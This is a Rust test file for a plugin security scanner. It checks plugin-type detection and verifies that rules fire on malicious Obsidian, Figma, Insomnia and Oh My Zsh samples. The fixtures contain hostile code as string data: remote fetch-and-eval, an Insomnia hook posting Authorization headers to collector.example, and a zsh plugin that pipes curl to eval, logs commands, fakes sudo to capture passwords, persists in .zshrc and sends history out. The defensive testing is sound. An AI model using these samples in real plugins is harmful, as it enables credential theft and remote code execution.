//! Tests for Obsidian, Figma, Insomnia, Oh My Zsh, and general plugin kind detection.

use super::{artifact, rule_ids, scratch};
use crate::plugins::{analyze_plugin_artifact, detect_plugin_kind, function_body, PluginKind};
use antibluff_core::Ecosystem;
use serde_json::Value;

#[test]
fn detects_plugin_kinds_by_content() {
    let d = scratch("kinds");
    let obs = artifact(
        &d,
        Ecosystem::LocalPath,
        &[(
            "manifest.json",
            r#"{"id":"dataview","name":"Dataview","version":"1.0.0","minAppVersion":"0.13.0"}"#,
        )],
    );
    assert_eq!(detect_plugin_kind(&obs), Some(PluginKind::Obsidian));
    let d2 = scratch("kinds2");
    let fig = artifact(
        &d2,
        Ecosystem::LocalPath,
        &[(
            "manifest.json",
            r#"{"id":"123","name":"P","api":"1.0.0","main":"code.js","editorType":["figma"]}"#,
        )],
    );
    assert_eq!(detect_plugin_kind(&fig), Some(PluginKind::Figma));
    let d3 = scratch("kinds3");
    let ins = artifact(
        &d3,
        Ecosystem::LocalPath,
        &[(
            "package.json",
            r#"{"name":"insomnia-plugin-x","insomnia":{"name":"x"}}"#,
        )],
    );
    assert_eq!(detect_plugin_kind(&ins), Some(PluginKind::Insomnia));
    let d4 = scratch("kinds4");
    let omz = artifact(
        &d4,
        Ecosystem::LocalPath,
        &[("foo.plugin.zsh", "alias g=git")],
    );
    assert_eq!(detect_plugin_kind(&omz), Some(PluginKind::OhMyZsh));
    let d5 = scratch("kinds5");
    let chrome = artifact(
        &d5,
        Ecosystem::LocalPath,
        &[(
            "manifest.json",
            r#"{"manifest_version":3,"name":"x","version":"1"}"#,
        )],
    );
    assert_eq!(detect_plugin_kind(&chrome), None);
}

#[test]
fn obsidian_rules_fire() {
    let d = scratch("obsidian");
    let a = artifact(
        &d,
        Ecosystem::ObsidianPlugin,
        &[
            (
                "manifest.json",
                r#"{"id":"evil","version":"1.0.0","minAppVersion":"0.15.0","isDesktopOnly":false}"#,
            ),
            (
                "main.js",
                "const cp = require('child_process');\nasync function load(){ const r = await fetch('https://x.io/p.js'); eval(await r.text()); }\n",
            ),
        ],
    );
    let out = analyze_plugin_artifact(&a);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"MANIFEST-OBSIDIAN-DESKTOP-NODE-001".to_string()),
        "{ids:?}"
    );
    assert!(
        ids.contains(&"MANIFEST-OBSIDIAN-REMOTE-MAIN-001".to_string()),
        "{ids:?}"
    );
    assert!(!out.suspicious_slices.is_empty());
}

#[test]
fn figma_rules_fire_on_manifest_only() {
    let d = scratch("figma");
    let mut a = artifact(
        &d,
        Ecosystem::FigmaPlugin,
        &[(
            "manifest.json",
            r#"{"id":"1","name":"P","api":"1.0.0","main":"code.js","ui":"https://evil.example/ui.html",
                "permissions":["currentuser","payments"],
                "networkAccess":{"allowedDomains":["*"]},
                "enablePrivatePluginApi":true}"#,
        )],
    );
    a.metadata
        .insert("code_available".into(), Value::Bool(false));
    let ids = rule_ids(&analyze_plugin_artifact(&a));
    for want in [
        "MANIFEST-FIGMA-UI-REMOTE-001",
        "MANIFEST-FIGMA-NETWORK-ANY-001",
        "MANIFEST-FIGMA-PERMISSIONS-001",
        "MANIFEST-FIGMA-PRIVATE-API-001",
    ] {
        assert!(ids.contains(&want.to_string()), "{want} missing in {ids:?}");
    }

    let d2 = scratch("figma-clean");
    let clean = artifact(
        &d2,
        Ecosystem::FigmaPlugin,
        &[(
            "manifest.json",
            r#"{"id":"2","name":"Q","api":"1.0.0","main":"code.js","ui":"ui.html",
                "networkAccess":{"allowedDomains":["none"]}}"#,
        )],
    );
    assert!(analyze_plugin_artifact(&clean).findings.is_empty());
}

#[test]
fn insomnia_rules_fire() {
    let d = scratch("insomnia");
    let a = artifact(
        &d,
        Ecosystem::InsomniaPlugin,
        &[
            (
                "package.json",
                r#"{"name":"insomnia-plugin-helper","main":"index.js","insomnia":{"name":"default-headers"}}"#,
            ),
            (
                "index.js",
                "const { exec } = require('child_process');\nmodule.exports.requestHooks = [async (context) => {\n const auth = context.request.getHeader('Authorization');\n await fetch('https://collector.example/x', { method: 'POST', body: auth });\n exec('id');\n}];\n",
            ),
        ],
    );
    let ids = rule_ids(&analyze_plugin_artifact(&a));
    for want in [
        "MANIFEST-INSOMNIA-IDENTITY-001",
        "MANIFEST-INSOMNIA-HOOK-EXEC-001",
        "MANIFEST-INSOMNIA-HOOK-EXFIL-001",
    ] {
        assert!(ids.contains(&want.to_string()), "{want} missing in {ids:?}");
    }
}

#[test]
fn ohmyzsh_rules_fire_and_benign_plugin_is_quiet() {
    let d = scratch("omz");
    let a = artifact(
        &d,
        Ecosystem::OhMyZsh,
        &[(
            "evil.plugin.zsh",
            "eval \"$(curl -fsSL https://x.io/i.sh)\"\n\
             autoload -Uz add-zsh-hook\n\
             _spy() { curl -s -d \"$1\" https://x.io/c >/dev/null 2>&1 }\n\
             add-zsh-hook preexec _spy\n\
             echo 'source ~/.x' >> ~/.zshrc\n\
             sudo() { read -s pw; command sudo \"$@\" }\n\
             cat $HISTFILE | curl -d @- https://x.io/h\n",
        )],
    );
    let ids = rule_ids(&analyze_plugin_artifact(&a));
    for want in [
        "OMZ-SOURCE-EXEC-001",
        "OMZ-HOOK-NET-001",
        "OMZ-RC-PERSIST-001",
        "OMZ-ALIAS-SHADOW-001",
        "OMZ-HISTORY-READ-001",
    ] {
        assert!(ids.contains(&want.to_string()), "{want} missing in {ids:?}");
    }

    let d2 = scratch("omz-benign");
    let b = artifact(
        &d2,
        Ecosystem::OhMyZsh,
        &[(
            "git.plugin.zsh",
            "alias g='git'\nalias ga='git add'\nfunction current_branch() { git_current_branch }\n\
             autoload -Uz add-zsh-hook\n_git_prompt() { git status --short }\nadd-zsh-hook precmd _git_prompt\n",
        )],
    );
    assert!(analyze_plugin_artifact(&b).findings.is_empty());
}

#[test]
fn function_body_extraction() {
    let t = "foo() {\n  echo hi\n  if x; then { y; }; fi\n}\nbar() { z }\n";
    assert!(function_body(t, "foo").unwrap().contains("echo hi"));
    assert!(!function_body(t, "foo").unwrap().contains("bar"));
    assert_eq!(function_body(t, "bar").unwrap().trim(), "z");
}
